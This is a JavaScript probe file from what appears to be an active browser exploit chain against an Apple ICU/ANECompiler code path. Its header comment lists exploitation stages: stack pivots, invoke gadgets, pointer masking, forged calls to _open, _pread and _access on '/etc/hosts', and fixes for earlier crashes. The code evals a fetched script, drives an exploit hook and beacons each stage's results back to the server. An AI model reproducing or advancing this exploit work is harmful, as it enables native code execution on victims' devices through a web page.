/* g1_invoke_probe.js -- standalone live probe for the 24A437 ANECompiler
   std::function invoke dispatcher (RESEARCH.md §1.2.1 / RESEARCH.md §1.2.1).

   Usage on the held Guava/Air page (eval channel, or paste into the Inspector
   after /nc-native.js has loaded):

     var r = await (0, eval)(await (await fetch('/g1_invoke_probe.js')).text());

   or directly through the row hook (?g1test=1 in the page query):
     window.__nc.g1testLive(logFn, {sel: "dirs,accs", diag: true})

   The probe requires the row-chunk globals (window.__rr, window.NCX,
   window.__pg.g=1).  ?g1sel= (opts.sel) picks stages, comma-separated; with no
   selection every stage below runs in this order:

     p0      gates, always: invoke slot 0x1ebecba28 -> 0x1abde7cd8, pivot
             0x1eb3a9308 -> 0x1a353425c, _getgid 0x271421dc0 -> 0x237f0431c,
             _pread, _close, _open, _access; live qword & 0x7fffffffff ==
             target + S, plus the live code qword ivCode
     dir     pivot -> _getgid (the established shape; harness sanity)
     dir2    dry-run of the invoke-struct writes, then plain pivot -> _getgid
     invlo   direct invoke entry with x8=0 (b.lo straight to the retab)
     invlo_p pivot -> invoke, x8=0
     inv1    direct invoke -> _getgid, bit1=1, zero x0..x3
     inv0    direct invoke -> _getgid, bit1=0 (tail _free(0))
     dirs    pivot -> _getgid with chunkNativeStart ([ut+0x20]) = 0
     ptab    passive: read [ut+0x38] and its 14 entries (masked)
     p20     safe pivot -> _getgid, one next(); reports [ut+0x20] before/after
             (a start > 0 would make the next setNativeIndex re-enter the
             invoke gadget with x1=0 -- the .ips root cause)
     inv1s   chunkNativeStart = 0, invoke -> _getgid, 3 next() calls
     accv    iterator pre-advanced once (chunkNativeStart stays 1), then
             invoke -> _access("/etc/hosts", F_OK), ONE next()  [the shape
             that can actually hold chunkNativeStart=1: the plant writes
             [ut+0x20] last because the [ut+0x28] store bumps its high32]
     accs    chunkNativeStart = 0, invoke -> _access("/etc/hosts", F_OK), ONE
             next(); a 0 return makes _utext_next32 return -1 -> t.next()
             done:true, the observable proof that the blraaz dispatch ran.
             Fails closed at plant now (write64Any drops a zero store).
     inv1v   iterator pre-advanced once (chunkNativeStart stays 1), then
             invoke -> _getgid, 3 next() calls
     close0  invoke -> _close(0) (bit1=0, x0=0 -> tail _free(0))
     open    invoke -> _open("/etc/hosts", 0, 0)
     pre4    invoke -> _pread(fd, buf, 4, 4)   (after close0/open: fd 0)
     pre0    invoke -> _pread(fd, buf, 4, 0)
     inv2    pivot -> invoke -> _getgid, bit1=1

   Every stage is posted as /beacon/nc/g1_<stage>?v=... BEFORE the next native
   call, so a renderer death mid-stage leaves the prior stage on the wire.  The
   invoke loop stages also post loop_pre/loop_post per next() call.

   chunkNativeStart = 0 (g1s stages) was the RESEARCH.md §1.2.1 correction: the
   first [pf+0x20] call of the walk is utext_setNativeIndex's, and it passes
   x1 = the RuleBasedBreakIterator native index (0), not our struct -- the
   invoke gadget's first load ldr x8,[x1,#0x30] then faults at 0x30.  The
   gqg3005 roll (2026-12-20) still crashed with x1=0 in setNativeIndex even
   with [ut+0x20] = 0: the first _utext_next32 call updates the UText's chunk
   fields, so a SECOND setNativeIndex sees i < chunkNativeStart.  Hence ONE
   next() per access stage, and the ptab/p20 stages that read the provider
   table and measure [ut+0x20] around one safe pivot next().

   The return value is the full JSON summary; the last beacon 'result' carries
   it too (truncated to 1200 chars like the other probes).
 */
(function () {
  "use strict";
  var opts = {};
  try {
    if (typeof window !== "undefined" && window.__g1Opts) opts = window.__g1Opts;
  } catch (e) {}
  function post(tag, val) {
    var s;
    try { s = typeof val === "string" ? val : JSON.stringify(val); }
    catch (e) { s = String(val); }
    var u = "/beacon/" + encodeURIComponent("nc/g1_eval_" + tag) +
            "?v=" + encodeURIComponent(String(s).slice(0, 1200));
    try { if (navigator.sendBeacon && navigator.sendBeacon(u)) return; } catch (e) {}
    try { (new Image()).src = u; } catch (e) {}
  }
  if (typeof window === "undefined" || !window.__nc ||
      typeof window.__nc.g1testLive !== "function") {
    post("error", "window.__nc.g1testLive missing (nc-native.js not loaded?)");
    return { e: "nolive" };
  }
  var out = window.__nc.g1testLive(function (tag, val) { post(tag, val); }, opts);
  post("result", out);
  return out;
})();
